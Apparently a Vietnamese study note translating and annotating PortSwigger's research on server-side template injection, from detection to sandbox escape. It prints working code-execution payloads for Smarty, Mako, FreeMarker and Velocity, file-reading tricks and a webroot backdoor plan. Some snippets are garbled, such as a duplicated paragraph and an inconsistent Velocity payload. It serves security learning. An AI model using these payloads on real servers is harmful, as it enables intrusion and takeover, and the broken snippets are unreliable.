**SSTI (Portswigger)**

Các ứng dụng web thường sử dụng **template engine** (bộ máy xử lý mẫu) để hiển thị dữ liệu động trên trang web hoặc email.
Nếu dữ liệu người dùng được chèn vào template một cách không an toàn, sẽ dẫn đến [Server-Side Template Injection (SSTI)](https://portswigger.net/web-security/server-side-template-injection) – một lỗ hổng nghiêm trọng thường bị nhầm với [Cross-Site Scripting (XSS)](https://portswigger.net/web-security/cross-site-scripting) hoặc bị bỏ sót.
Điểm khác biệt là:
- XSS chỉ tấn công trình duyệt của người dùng.
- SSTI có thể tấn công trực tiếp vào máy chủ, thậm chí chiếm quyền điều khiển (Remote Code Execution – RCE), biến mọi ứng dụng bị ảnh hưởng thành bàn đạp tấn công các hệ thống khác

Lỗ hổng SSTI có thể phát sinh do:
- Lỗi của lập trình viên.
- Cố ý cho phép người dùng tùy chỉnh template để cung cấp chức năng nâng cao (thường gặp ở wiki, blog, hệ thống quản trị nội dung, ứng dụng marketing).
Nhiều template engine đã có chế độ **sandbox** để xử lý template từ người dùng một cách an toàn. 
Tuy nhiên, nghiên cứu này chỉ ra cách phát hiện và khai thác SSTI, và cho thấy nó được áp dụng để khai thác RCE zerodays cho 2 ứng dụng web doanh nghiệp được deploy rộng rãi. 
Khai thác chung được thể hiện cho 5 Template Engine phổ biến bao gồm cả việc **vượt qua sandbox** để thực thi mã tùy ý dù mục đích duy nhất của sandbox là xử lý các mẫu do người dùng cung cấp một cách an toàn.

(Chế độ **Sandbox** là 1 cơ chế bảo mật (môi trường hạn chế, cách ly) của các template engine, được thiết kế để chạy template trong “vùng cách ly” (sandbox) — hạn chế quyền của template, ngăn template truy cập hoặc thực thi các thứ nguy hiểm (ví dụ `__globals__`, `os.popen`, truy cập tới thuộc tính/method nhạy cảm), từ đó giảm rủi ro SSTI → RCE khi bạn phải xử lý template/chuỗi do user cung cấp)

For a slightly less dry account of this research, you may prefer to watch [my Black Hat USA presentation on this topic](https://www.youtube.com/watch?v=3cT0uE7Y87s). This research is also available as [printable whitepaper](https://portswigger.net/knowledgebase/papers/serversidetemplateinjection.pdf), and you can find an overview with interactive labs in our [Web Security Academy](https://portswigger.net/web-security/server-side-template-injection).

**A. Giới thiệu**
- Ứng dụng web thường sử dụng template systems như [Twig](http://twig.sensiolabs.org/) và [FreeMarker](http://freemarker.org/) để nhúng nội dung động vào trong web pages và email. Template Injection xảy ra khi dữ liệu đầu vào của người dùng được nhúng trong 1 template theo cách ko an toàn. 
- Ứng dụng email marketing sử dụng Twig để chào người nhận. Nếu tên chỉ được truyền vào template, mọi thứ sẽ hoạt động an toàn:
```
$output = $twig->render("Dear {first_name},", array("first_name" => $user.first_name) ); 
```
- Tuy nhiên, nếu người dùng được phép chỉnh sửa toàn bộ nội dung email:
```
$output = $twig->render($_GET['custom_email'],  array("first_name" => $user.first_name) );
```
->Người dùng có thể chèn cú pháp template

- Trong ví dụ này, người dùng kiểm soát trực tiếp nội dung của template thông qua tham số **GET** `custom_email`, thay vì chỉ điều khiển một giá trị được truyền vào template.
- Điều này dẫn đến một lỗ hổng XSS rất dễ nhận ra.
Tuy nhiên, XSS chỉ là dấu hiệu của một lỗ hổng tinh vi và nghiêm trọng hơn.
- Đoạn mã này thực tế đã mở ra một bề mặt tấn công (attack surface) rất rộng nhưng dễ bị bỏ qua.
- Kết quả trả về từ hai thông điệp chào hỏi dưới đây cho thấy có dấu hiệu của một lỗ hổng **server-side**:

```
custom_email={{7*7}}

49
```

```
custom_email={{self}}

Object of class __TwigTemplate_7ae62e582f8a35e5ea6cc639800ecf15b96c0d6f78db3538221c1145580ca4a5 could not be converted to string

{{self}} là cố gắng in đối tượng nội bộ của template engine. Thông báo lỗi lộ ra tên lớp nội bộ của engine (__TwigTemplate_...) — điều này:
Xác nhận thêm rằng ứng dụng dùng Twig (hoặc engine tương tự) — rất hữu ích cho kẻ tấn công để chọn payload phù hợp.
Làm lộ thông tin nội bộ (information disclosure) và có thể cho thấy engine cố gắng truy cập thuộc tính/đối tượng nội bộ — một bước để xây dựng chuỗi tấn công/phân tích sâu hơn.
```
- Những gì chúng ta thấy ở đây thực chất là **thực thi mã phía máy chủ (server-side code execution)** bên trong một môi trường sandbox.
- Tùy thuộc vào loại template engine được sử dụng, kẻ tấn công có thể thoát khỏi sandbox và thực thi mã tùy ý.
- Lỗ hổng này thường phát sinh khi lập trình viên **cố ý** cho phép người dùng gửi hoặc chỉnh sửa template — một số template engine cung cấp chế độ bảo mật (**secure mode**) cho mục đích này.
- Nó không chỉ giới hạn ở các ứng dụng marketing — bất kỳ tính năng nào cho phép người dùng nhập nội dung nâng cao (markup) đều có thể dễ dàng bị ảnh hưởng, bao gồm wiki, đánh giá (reviews) hoặc thậm chí là bình luận (comments).
- SSTI cũng có thể phát sinh **vô tình**, khi bạn **ghép trực tiếp dữ liệu người dùng vào template** thay vì đưa nó như một biến an toàn. Điều này có vẻ hơi trái ngược với trực giác, nhưng thực tế tương tự như lỗ hổng [SQL Injection](https://portswigger.net/web-security/sql-injection) xảy ra trong các câu lệnh **prepared statement** được viết kém ("dùng prepared statement" nhưng lại nối chuỗi vào SQL trước khi chuẩn bị: về bản chất vẫn là SQL concat)— một lỗi khá phổ biến.
- **Chú thích**:
Prepared Statement: 
  **Prepare**: client gửi câu SQL với placeholder đến DB (ví dụ SELECT * FROM users WHERE username = ?).
  **Bind**: client gửi giá trị cho các placeholder (ví dụ ("alice",) ).
  **Execute**: DB chạy câu đã được chuẩn bị với giá trị đã bind.
→ DB biết rõ đâu là mã SQL và đâu là dữ liệu; dữ liệu chỉ được đối xử như giá trị (không được parse thành mã SQL).
VD: 
```
# Python (psycopg2)
user = request.args.get('user')
sql = "SELECT * FROM users WHERE username = '" + user + "';"
cur.execute(sql)   # vẫn bị SQLi

Vì sao sai: bạn đã tạo SQL chứa input độc hại trước khi gọi execute — DB nhận chuỗi đã bị chèn.
```
Sửa (đúng)
```
sql = "SELECT * FROM users WHERE username = %s;"
cur.execute(sql, (user,))

 execute() nhận hai tham số: câu SQL (vẫn chứa placeholder) và một tuple/list các giá trị để bind (ở ví dụ này là tuple có 1 phần tử (user,)).
 Driver sẽ gửi câu đã chuẩn bị và các tham số riêng cho DB (hoặc thực hiện binding an toàn trên client), DB chèn giá trị an toàn ở chỗ %s mà không parse giá trị như mã SQL.
```
- Hơn nữa, việc tiêm template vô tình (unintentional template injection) **rất dễ bị bỏ sót**, vì thường sẽ không có dấu hiệu rõ ràng. Giống như mọi lỗ hổng dựa trên input, dữ liệu đầu vào có thể xuất phát từ các nguồn gián tiếp (**out-of-band sources**). Ví dụ: nó có thể xảy ra dưới dạng biến thể của **Local File Include (LFI)**, khai thác bằng các kỹ thuật LFI kinh điển như chèn mã vào file log, [session files](http://www.ush.it/2008/07/09/local-file-inclusion-lfi-of-session-files-to-root-escalation/) hoặc [/proc/self/env](http://www.ush.it/2008/08/18/lfi2rce-local-file-inclusion-to-remote-code-execution-advanced-exploitation-proc-shortcuts/).
- Thuật ngữ **"Server-Side"** được sử dụng để phân biệt với các lỗ hổng trong các thư viện **template phía client-side** như jQuery và KnockoutJS. Tiêm template phía client thường được lợi dụng để thực hiện tấn công XSS, như [detailed by Mario Heiderich](https://code.google.com/p/mustache-security/). 
- Bài viết này chỉ tập trung vào **tấn công template phía máy chủ (server-side templating)**, với mục tiêu **thực thi mã tùy ý**

**B. Phương pháp khai thác Template Injection**

- Tôi đã xây dựng phương pháp tổng quát dưới đây nhằm mô tả một quy trình tấn công hiệu quả, dựa trên kinh nghiệm của tôi khi kiểm thử nhiều ứng dụng và template engine có lỗ hổng:
![image](https://hackmd.io/_uploads/S1vbRLK_eg.png)

**1. Detect (Phát hiện)**
- Lỗ hổng này có thể xuất hiện trong hai ngữ cảnh khác nhau, mỗi ngữ cảnh cần một phương pháp phát hiện riêng:
**a. Plaintext context**
- Hầu hết các ngôn ngữ template đều hỗ trợ context 'văn bản' dạng tự do, cho phép bạn nhập trực tiếp HTML. Nó thường xuất hiện theo 1 trong các cách sau
```
smarty = Hello {user.name} //truyền vào là thuộc tính name của object user
Hello user1


freemarker = Hello ${username} 
Hello newuser

any = <b>Hello</b>
<b>Hello</b>
```
- Trường hợp này thường dẫn đến **XSS**, vì vậy sự xuất hiện của XSS có thể được dùng làm dấu hiệu để thử nghiệm kỹ hơn về khả năng tồn tại SSTI.
- Các ngôn ngữ template thường dùng cú pháp được thiết kế để **không trùng** với ký tự trong HTML thông thường, nên việc đánh giá bảo mật kiểu blackbox (hộp đen) bằng tay rất dễ bỏ sót lỗi SSTI.
- Để phát hiện, chúng ta cần **kích hoạt việc xử lý** của template engine bằng cách chèn một câu lệnh. Dù có rất nhiều ngôn ngữ template khác nhau, nhưng nhiều ngôn ngữ lại chia sẻ một số đặc điểm cú pháp cơ bản. Ta có thể tận dụng điều này bằng cách gửi **payload chung, không phụ thuộc engine** (template-agnostic), sử dụng các phép toán cơ bản để phát hiện nhiều template engine chỉ với **một yêu cầu HTTP**:
```
smarty = Hello ${7*7}
Hello 49


freemarker = Hello ${7*7}
Hello 49
```
**b. Code context**
- Dữ liệu người dùng cũng có thể được đặt **bên trong một câu lệnh template**, thường là ở dạng tên biến:
```
personal_greeting = username

Hello user01
```
(kiểu như mình đăng ký 1 cái tên nào đó, sau đó nó sẽ hiển thị là Hello + cái tên mình đăng kí)
- Biến thể này thậm chí còn dễ bị bỏ qua hơn trong quá trình kiểm thử, vì nó ko dẫn đến XSS rõ ràng và gần như ko thể phân biệt được với 1 phép tra cứu hashmap đơn giản. Khi thay đổi giá trị của `username` thường sẽ dẫn đến kết quả rỗng hoặc lỗi ứng dụng. 
- Có thể phát hiện biến thể này 1 cách chắc chắn bằng cách đầu tiên xác minh tham số ko bị XSS trực tiếp, sau đó thoát khỏi câu lệnh Template (tức đóng dấu `}}`) và chèn HTML tag sau nó:
```
personal_greeting = username<tag> 

Hello //kq trả về là rỗng
```
```
personal_greeting = username}}<tag>

Hello user01 <tag>
```
**2. Indentify (Xác định Template Engines)**
- Sau khi phát hiện có template injection, bước tiếp theo là xác định loại template engine đang được sử dụng. Bước này đôi khi đơn giản đến mức chỉ cần gửi một cú pháp sai, vì một số template engine sẽ tự “lộ diện” trong thông báo lỗi trả về.
- Tuy nhiên, kỹ thuật này sẽ thất bại nếu thông báo lỗi bị tắt và cũng không phù hợp để tự động hóa.
- Thay vào đó, chúng tôi đã tự động hóa quy trình này trong Burp Suite bằng cách sử dụng **cây quyết định (decision tree)** với các payload đặc trưng cho từng ngôn ngữ.
- Mũi tên **màu xanh**: phản hồi “thành công” (success).
- Mũi tên **màu đỏ**: phản hồi “thất bại” (failure).
- Trong một số trường hợp, **một payload duy nhất** có thể cho ra nhiều kết quả thành công khác nhau
VD: Payload là `{{7*'7'}}` sẽ cho kết quả:
+) `49` trong Twig 
+) `7777777` trong Jinja2
+) Và không trả về kết quả nếu không sử dụng template engine nào (hoặc là sử dụng loại khác)
![image](https://hackmd.io/_uploads/rJAi0vtOxe.png)

**3. Exploit (Khai thác)**
**a. Read**
- Bước đầu tiên sau khi phát hiện template injection và xác định được template engine đang sử dụng là đọc documentation (tài liệu hướng dẫn).
- Tầm quan trọng của bước này không nên bị xem nhẹ; một trong những lỗ hổng zero-day được trình bày sau đây đã được phát hiện hoàn toàn nhờ việc nghiên cứu kỹ tài liệu. Những mục cần đặc biệt chú ý gồm:
+)  **'For Template Authors'** (Dành cho tác giả template) -> bao gồm các syntax cơ bản
+) **'Security Considerations'** (Các lưu ý về bảo mật) -> rất có thể người phát triển ứng dụng bạn đang kiểm thử chưa đọc phần này, và nó có thể chứa 1 số gợi ý hữu ích
+) Danh sách các phương thức (Methods), hàm (functions), bộ lọc (filters) và variables tích hợp sẵn
+) Danh sách các extensions/plugins - một số có thể được bật theo mặc định
**b. Explore**
- Giả sử chưa tìm ra khai thác nào rõ ràng, bước tiếp theo là khám phá môi trường để xác định chính xác những gì bạn có quyền truy cập. 
- Bạn có thể tìm thấy: 
+) Các **đối tượng mặc định** do **template engine** cung cấp.
+) Các **đối tượng đặc thù (object)** của ứng dụng được **lập trình viên truyền vào template**.

- Nhiều Template Systems cung cấp một Object `self` hoặc Object `namespace` (Object này hoạt động như 1 "hộp" chứa tất cả các biến, hàm và object mà bạn có thể sử dụng trong template - tất cả các thành phần đang nằm trong phạm vi (scope))), cùng với cách liệt kê thuộc tính và phương thức của đối tượng đó.

Chưa kiểm chứng:
```
<p>Chào mừng, {{ self.user.name }}!</p>

<ul>
{% for attr in user.__dict__ %}
  <li>{{ attr }}</li>
{% endfor %}
</ul>
```
- Nếu không có sẵn đối tượng self, bạn sẽ phải brute-force tên biến. Tôi đã tạo một danh sách từ khóa (wordlist) cho việc này bằng cách thu thập tên biến GET/POST từ các dự án PHP trên GitHub, và công khai danh sách đó thông qua [SecLists](https://github.com/danielmiessler/SecLists/blob/25d4ac447efb9e50b640649f1a09023e280e5c9c/Discovery/Web-Content/burp-parameter-names.txt) và bộ wordlist của **Burp Intruder**.
- Các Object do lập trình viên cung cấp đặc biệt có khả năng chứa thông tin nhạy cảm và có thể khác nhau giữa các template trong cùng một ứng dụng, vì vậy quá trình này **nên được áp dụng cho từng template riêng biệt**.
**c. Attack**
- Đến thời điểm này, bạn sẽ có cái nhìn rõ ràng về **bề mặt tấn công** mà mình có thể khai thác và có thể tiếp tục sử dụng các kỹ thuật kiểm thử bảo mật truyền thống, rà soát từng hàm để tìm lỗ hổng. 
- Điều quan trọng là phải đặt việc kiểm thử trong bối cảnh của toàn bộ ứng dụng, vì một số hàm có thể được sử dụng để khai thác các tính năng đặc thù của ứng dụng.
- Các ví dụ tiếp theo sẽ minh họa việc lợi dụng template injection để:
•	Tạo đối tượng tùy ý.
•	Đọc/ghi file tùy ý.
•	Thực hiện Remote File Include.
•	[information disclosure](https://portswigger.net/web-security/information-disclosure) (Tiết lộ thông tin).
•	Leo thang đặc quyền.
**C. Exploit Development (Phát triển khai thác)**
- Tôi đã kiểm tra nhiều template engine phổ biến để minh họa cách áp dụng phương pháp khai thác này trong thực tế, đồng thời chứng minh mức độ nghiêm trọng của vấn đề.
- Những phát hiện này có thể khiến người ta nghĩ rằng lỗi nằm ở chính template engine, nhưng trừ khi engine được quảng cáo là an toàn cho **template do người dùng gửi lên**, trách nhiệm ngăn chặn **template injection** cuối cùng vẫn thuộc về lập trình viên ứng dụng web.
- Đôi khi, chỉ cần 30 giây đọc tài liệu là đã đủ để đạt được RCE.
- Ví dụ, khai thác Smarty không có sandbox dễ dàng như sau:
```
{php}echo `id`;{/php}
```
**Mako** cũng dễ khai thác tương tự:
```
<%
import os
x=os.popen('id').read()
%>

${x}
```
`%< ... %>` (hoặc `<% ... %>`) trong Mako là khối mã Python được thực thi khi template render.
 `os.popen('id').read()` mở shell và đọc kết quả; `${x}` in ra kết quả.
Nếu template có nguồn từ input không tin cậy, attacker chèn mã Python (như gọi `os.system`, `subprocess`, `__import__('os')`...) ⇒ thực thi lệnh tùy ý
- Tuy nhiên nhiều Template Engines cố gắng **ngăn chặn logic của ứng dụng xâm nhập vào các Template** bằng cách hạn chế khả năng thực thi mã tuỳ ý của chúng. (Không cho phép viết `if/for/import/exec` tự do trong template)
- Một số Template Engines khác cố gắng hạn chế và tạo Sandbox cho các Template như một biện pháp bảo mật để cho phép xử lý an toàn các dữ liệu đầu vào ko đáng tin cậy. 
- Với các biện pháp này, việc phát triển một **template backdoor** có thể trở nên khá thách thức

**D. FreeMarker**
- FreeMarker là 1 trong những ngôn ngữ Template Java phổ biến nhất, và là ngôn ngữ mà tôi tháy người dùng tiếp xúc thường xuyên nhất. 
- Điều này khiến tôi ngạc nhiên khi trang web chính thức của nó giải thích rõ ràng về **mối nguy hiểm khi cho phép người dùng tải template lên**: 
- **Hỏi**:Tôi có thể cho phép người dùng tải template lên không và rủi ro bảo mật là gì?
- **Đáp**: Nói chung là không nên, trừ khi những người dùng đó là quản trị viên hệ thống hoặc nhân sự đáng tin cậy.
Hãy coi template là một phần của mã nguồn, giống như các tệp *.java.
Nếu bạn vẫn muốn cho phép người dùng tải template, hãy xem xét những điều sau:
http://freemarker.org/docs/app_faq.html#faq_template_uploading_security

- Ẩn sau một số rủi ro nhỏ hơn như Denial of Service, chúng ta tìm thấy điều này: 
"
 - Hàm built-in `new (Configuration.setNewBuiltinClassResolver, Environment.setNewBuiltinClassResolver)`: 
 - Nó được sử dụng trong templates như `"com.example.SomeClass?new()"`, quan trọng cho các thư viện FTL được triển khai một phần bằng Java, nhưng không cần thiết cho các template bình thường.
 - Mặc dù bạn không thể dùng cú pháp `?new()` để khởi tạo các Class Java tùy ý là Class`TemplateModel`, nhưng Freemarker lại có Class TemplateModel có thể được sử dụng để tạo các Object Java tùy ý, qua đó vượt qua hạn chế ban đầu. Các `TemplateModel` "nguy hiểm" khác có thể tồn tại trong Class Path của bạn (Các thư viện khác có thể có các lớp TemplateModel nguy hiểm khác trong classpath). Thêm vào đó, ngay cả khi một Class ko triển khai TemplateModel, mã trong khối khởi tạo tĩnh (static initialization block) của nó vẫn có thể được chạy, gây ra các tác dụng phụ không mong muốn(chưa kiểm chứng). Để tránh điều này, bạn nên sử dụng `TemplateClassResolver` để hạn chế các Class có thể truy cập (có thể dựa trên Template nào yêu cầu chúng), chẳng hạn như `TemplateClassResolver.ALLOWS_NOTHING_RESOLVER`The `new` built-in `(Configuration.setNewBuiltinClassResolver, Environment.setNewBuiltinClassResolver)`: Nó được sử dụng trong templates như `"com.example.SomeClass?new()"`, và nó quan trọng đối với các thư viện FTL được triển khai một phần bằng Java, nhưng ko cần thiết trong các Template thông thường. Mặc dù bạn không thể dùng cú pháp `?new()` để khởi tạo các lớp Java tùy ý (không thể tạo Class `TemplateModel`), nhưng Freemarker lại có chứa Class TemplateModel có thể được sử dụng để tạo các Object Java tùy ý, qua đó vượt qua hạn chế ban đầu. Các `TemplateModel` "nguy hiểm" khác có thể tồn tại trong Class Path của bạn (Các thư viện khác có thể có các lớp TemplateModel nguy hiểm khác trong classpath). Thêm vào đó, ngay cả khi một Class ko triển khai TemplateModel, mã trong khối khởi tạo tĩnh (static initialization block) của nó vẫn có thể được chạy, gây ra các tác dụng phụ không mong muốn(chưa kiểm chứng). Để tránh điều này, bạn nên sử dụng `TemplateClassResolver` để hạn chế các Class có thể truy cập (có thể dựa trên Template nào yêu cầu chúng), chẳng hạn như `TemplateClassResolver.ALLOWS_NOTHING_RESOLVER` 
"

Gemini:
`Configuration.setNewBuiltinClassResolver`: Đây là phương thức bạn sử dụng để thiết lập một TemplateClassResolver cho Freemarker.

`TemplateClassResolver.ALLOWS_NOTHING_RESOLVER`: Đây là một trình giải quyết (resolver) được khuyến nghị, nó chặn tất cả các lớp, trừ một số lớp được cho phép rõ ràng
(Chưa kiểm chứng)

Cảnh báo này hơi khó hiểu, nhưng nó cho thấy rằng hàm built-in `new` có thể là một con đường khai thác đầy hứa hẹn. Tham khảo documentation về `new`:"Hàm built-in này có thể là một mối lo ngại về bảo mật vì Template Author có thể tạo những Object Java tuỳ ý và sau đó sử dụng chúng, miễn là chúng triển khai được `TemplateModel`. Ngoài ra Template Author có thể kích hoạt khởi tạo tĩnh cho các Class thậm chí ko triển khai TemplateModel. Nếu bạn cho phép người dùng dùng ko mấy tin cậy tải upload các Template, bạn chắc chắn nên xem xét chúng trong topic sau: http://freemarker.org/docs/ref_builtins_expert.html#ref_builtin_new"
Có những Class hữu ích nào triển khai `TemplateModel`? Hãy xem qua [Java Documentation](https://docs.oracle.com/javase/8/docs/api/org/w3c/dom/Document.html):
![image](https://hackmd.io/_uploads/S1zVv2tOlg.png)
Một trong những Class nổi bật là -`Execute`
Chi tiết xác nhận Class này đúng như những gì bạn mong đợi - lấy đầu vào và thực thi nó:
"public Class Execute implements (kế thừa giao diện) TemplateMethodModel. Cho phép FreeMarker có khả năng thực thi các lệnh bên ngoài. Class này sẽ fork (tạo bản sao) một process và inline (nội tuyến hoá) bất kỳ thứ gì mà process đó gửi đến stdout trong Template"
Sử dụng nó cũng dễ dàng:
```
<#assign
ex = "freemarker.template.utility.Execute"?new()>
${ ex("id") }

uid=119(tomcat7) gid=127(tomcat7) groups=127(tomcat7)
```
Payload này sẽ trở nên hữu ích sau đó

**E. Velocity**

Velocity, một ngôn ngữ Java Template phổ biến khác, khó khai thác hơn. Không có page 'Security Considerations' hữu ích để chỉ ra các hàm nguy hiểm nhất, và cũng không có danh sách rõ ràng về các biến mặc định. Ảnh chụp mặc định sau đây cho thấy công cụ Burp Intruder đang được sử dụng để tấn công bruteforce tên biến, với tên biến nằm bên trái trong cột "payload" và đầu ra của máy chủ nằm bên phải

![image](https://hackmd.io/_uploads/r1swh6Fdgx.png)
Giá trị `class` (được highlighted) trông đặc biệt hứa hẹn vì nó trả về một generic Object. Tìm kiếm trên Google sẽ dẫn ta đến `https://velocity.apache.org/tools/releases/2.0/summary.html`
"Class Tool: công cụ dùng dùng để sử dụng phản chiếu Java trong các Template
default key: `$class`"

Một method và một thuộc tính nổi bật: 
`$class.inspect(class/object/string)` --> trả về một instance ClassTool mới để inspect một Class hoặc 1 Object cụ thể
`$class.type` --> trả về Class thực tế đang được inspect
`https://velocity.apache.org/tools/releases/2.0/summary.html`
Nói cách khác, chúng ta có thể nối `$class.inspect` với `$class.type` để lấy tham chiếu đến các đối tượng tuỳ ý. Sau đó chúng ta có thể thực thi các lệnh shell tuỳ ý trên target systems bằng [Runtime.exec()](https://docs.oracle.com/javase/7/docs/api/java/lang/Runtime.html#exec%28java.lang.String%29). Điều này có thể được xác nhận bằng cách sử dụng Template sau, được thiết kế để tạo ra đỗ trễ thời gian đáng chú ý.
```
$class.inspect("java.lang.Runtime").type.getRuntime().exec("sleep 5").waitFor()

[5 second time delay] 
0
```
Việc lấy kết quả của lệnh shell phức tạp hơn một chút (dù sao thì đây cũng là Java):
```
#set ($str=$class.inspect("java.lang.Character").type)
#set ($chr=$class.inspect("java.lang.Character").type)
#set ($chr=$class.inspect("java.lang.Runtime").type.getRuntime().exec("whoami"))
$ex.waitFor()
#set($out=$ex.getInputStream())
#foreach($i in [1..$out.available()])
    $str.valueOf($chr.toChars($out.read()))
#end

tomcat7
```

Giải thích:
+) `#set($str=$class.inspect("java.lang.String").type)` 
* Lệnh `#set` dùng để gán một giá trị vào một biến.
* `$class.inspect(...)` là một cách để Velocity tải một lớp Java
* Payload này tải lớp `java.lang.String` và gán nó vào biến `$str`
+) `#set($chr=$class.inspect("java.lang.Character").type)` --> tải lớp `java.lang.Character` và gán nó vào biến `$chr`
+) `#set($ex=$class.inspect("java.lang.Runtime").type.getRuntime().exec("whoami"))`
* Tải lớp `java.lang.Runtime`
* Sử dụng `getRuntime()` để lấy đối tượng Runtime của Java
* Sử dụng `exec("whoami")` để thực thi lệnh shell `whoami` và gán đối tượng `Process` trả về vào biến `$ex` ( Khi bạn gọi `exec("whoami")`, Java sẽ tạo một tiến trình mới để chạy lệnh `whoami`. Hàm này trả về một đối tượng thuộc lớp `java.lang.Process`)
+) `$ex.waitFor()`
* Đây là một phương thức của lớp `Process`. `waitFor()` có nhiệm vụ dừng việc thực thi của chương trình cho đến khi tiến trình con (lệnh `whoami`) hoàn thành. Điều này rất quan trọng để đảm bảo rằng lệnh đã chạy xong và đầu ra của nó đã sẵn sàng để được đọc.
* `$ex` là một đối tượng `Process` của Java.
+) `#set($out=$ex.getInputStream())`
* Lấy luồng đầu ra (InputStream) từ đối tượng `Process` và gán vào biến `$out`
+) `#foreach($i in [1..$out.available()])`
* Bắt đầu một vòng lặp, lặp lại số lần bằng với số ký tự có sẵn trong luồng `$out`
+) `str.valueOf($chr.toChars($out.read()))`
* Đây là cách để đọc và hiển thị từng ký tự của kết quả đầu ra
* `$out.read()`-->Đọc từng byte (ký tự) từ luồng đầu ra của lệnh
* `$$chr.toChars(...)` -->Chuyển byte đó thành 1 mảng ký tự
* `$str.valueOf(...)` -->Chuyển mảng ký tự đó thành 1 chuỗi và hiển thị nó

**E. Smarty (Secure)**

[Smarty](http://www.smarty.net/) là một trong những ngôn ngữ PHP Template phổ biến nhất và cung cấp [chế độ bảo mật](http://www.smarty.net/docs/en/advanced.features.tpl#advanced.features.security) cho việc thực thi Template ko đáng tin cậy. Điều này áp dụng một WhiteList cho các hàm PHP an toàn, do đó các Template ko thể gọi trực tiếp `system()`. Tuy nhiên, nó ko ngăn cản chúng ta gọi các phương thức của bất kỳ class nào mà chúng ta có thể lấy được tham chiếu. DOCUMENTATION cho thấy biến tích hợp `$smarty` có thể được sử dụng để truy cập nhiều biến môi trường khác nhau, bao gồm cả vị trí của tệp hiện tại tại `$SCRIPT_NAME`. Tấn công brute force tên biến sẽ nhanh chóng hiển thị đối tượng `self`, là một tham chiếu đến Template hiện tại. Có rất ít DOC về điều này, nhưng toàn bộ mã đều có trên GitHub. Method [getStreamVariable](https://github.com/smarty-php/smarty/blob/fa269d418fb4d3687558746e67e054c225628d13/libs/sysplugins/smarty_internal_data.php#L385) rất hữu ích:
![image](https://hackmd.io/_uploads/ryL-0J5Olg.png)
```
public function getStreamVariable($variable){
    $_result = '';
    $fp = fopen($variable, 'r+');
    if ($fp){
        while (!feof($fp) && ($current_line = fgets($fp)) !== false){
            $_result .= $current_line;
        }
        fclose($fp);
        
        return $_result;
    }
    $smarty = isset($this->smarty) ? $this->smarty : $this;
    if ($smarty->error_unassigned){
        throw new SmartyException('Undefined stream variable "' . $variable . '"');
    } else {
        return null;
    }
}
....
```
Method `getStreamVariable` có thể được sử dụng để đọc bất kì một file nào mà server có quyền đọc và ghi trên đó
```
{self::getStreamVariable("file:///proc/self/loginuid")} 

1000
```
//`self::getStreamVariable(...)` : Kẻ tấn công gọi một hàm nội bộ của Smarty là `getStreamVariable()`.Hàm này có thể truy cập các "stream" (luồng) khác nhau của PHP, bao gồm cả luồng file.
//`"file:///proc/self/loginuid"`: Đây là tham số truyền vào, yêu cầu Smarty đọc nội dung của tệp `/proc/self/loginuid`. Tệp này chứa ID người dùng (UID) của tiến trình đang chạy ứng dụng web. Kết quả là 1000, cho thấy ứng dụng đang chạy với UID `1000`.

```
{self::getStreamVariable($SCRIPT_NAME)}
```
//Lệnh này tương tự như trên, nhưng nó sử dụng biến `$SCRIPT_NAME` của PHP. Biến này chứa đường dẫn của script PHP hiện tại.

//Khi thực thi, lệnh sẽ đọc và hiển thị mã nguồn của chính script đó, bao gồm cả các thông tin nhạy cảm như đường dẫn tới thư viện Smarty.
```
<?php
define("SMARTY_DIR", '/urs/share/php/Smarty/');
require_one(SMARTY_DIR. 'Smarty.class.php');
...
```
//`define("SMARTY_DIR",'/usr/share/php/Smarty/');`
`define()`: Đây là một hàm trong PHP dùng để định nghĩa một hằng số (constant).
`"SMARTY_DIR"`: Tên của hằng số.
`'/usr/share/php/Smarty/'`: Giá trị của hằng số, là đường dẫn tới thư mục chứa các tệp của Smarty trên hệ thống.
**Mục đích**: Việc định nghĩa hằng số này giúp việc quản lý đường dẫn trở nên dễ dàng hơn. Nếu đường dẫn thư mục Smarty thay đổi, bạn chỉ cần sửa đổi ở một nơi duy nhất.
//`require_once(SMARTY_DIR.'Smarty.class.php');`
`require_once()`: Đây là một câu lệnh trong PHP dùng để nhúng một tệp tin khác vào tệp hiện tại. Nó tương tự require, nhưng đảm bảo rằng tệp đó chỉ được nhúng một lần duy nhất, tránh lỗi định nghĩa lại.
`SMARTY_DIR`: Hằng số đã được định nghĩa ở trên, có giá trị là đường dẫn tới thư mục Smarty.
`'Smarty.class.php'`: Tên của tệp tin lớp chính của Smarty.
**Mục đích**: Dòng này có nhiệm vụ nhúng tệp tin chứa class chính của Smarty, giúp bạn có thể tạo đối tượng Smarty và sử dụng các tính năng của nó trong mã nguồn của mình.

Hơn nữa, chúng ta có thể gọi các static methods tuỳ ý. Smarty cung cấp một loạt các static class ko có giá trị, bao gồm [`Smarty_Internal_Write_File`](https://github.com/smarty-php/smarty/blob/fa269d418fb4d3687558746e67e054c225628d13/libs/sysplugins/smarty_internal_write_file.php#L16), có phương thức sau:
```
public function writeFile($_filepath, $_contents, Smarty $smarty)
```
của 
```
class Smarty_Internal_Write_File{
    public function writeFile($_filepath, $_contents, Smarty $smarty)
}
```
Class này mặc định được import khi gọi smarty internal right file với phương thức `writeFile`.
Hàm này được thiết kế để tạo và ghi đè files tuỳ ý, nên dễ dàng được sử dụng để tạo một PHP backdoor bên trong webroot, cho phép chúng ta kiểm soát gần như toàn bộ máy chủ. Có một điểm cần lưu ý - đối số thứ 3 có 1 gợi ý kiểu `Smarty`, vì vậy nó sẽ từ chối bất kỳ đầu vào nào ko phải kiểu `Smarty`. Điều này có nghĩa là chúng ta cần lấy 1 tham chiếu đến một Object `Smarty`.
Xem xét mã tiếp theo cho thấy method [self::clearConfig()](https://github.com/smarty-php/smarty/blob/fa269d418fb4d3687558746e67e054c225628d13/libs/sysplugins/smarty_internal_data.php#L372) là phù hợp:
```
/**
* Deassigns a single or all config variables
*
* @param  string $varname variable name or null
*
* @return Smarty_Internal_Data current Smarty_Internal_Data (or Smarty or Smarty_Internal_Template) instance for chaining
*/
public function clearConfig($varname = null)
{
    return Smarty_Internal_Extension_Config::clearConfig($this, $varname);
}
```
// Đoạn mã này là một phương thức của Smarty, được sử dụng để xóa các biến cấu hình.
//`public function clearConfig($varname = null)`
`public function`: Đây là một phương thức công khai, có thể được gọi từ bên ngoài đối tượng.
`clearConfig`: Tên của phương thức, có nghĩa là "xóa cấu hình".
`$varname = null`: Đây là một tham số tùy chọn. Nếu bạn muốn xóa một biến cấu hình cụ thể, bạn có thể truyền tên biến vào đây. Nếu tham số này là null (giá trị mặc định), nó sẽ xóa tất cả các biến cấu hình.
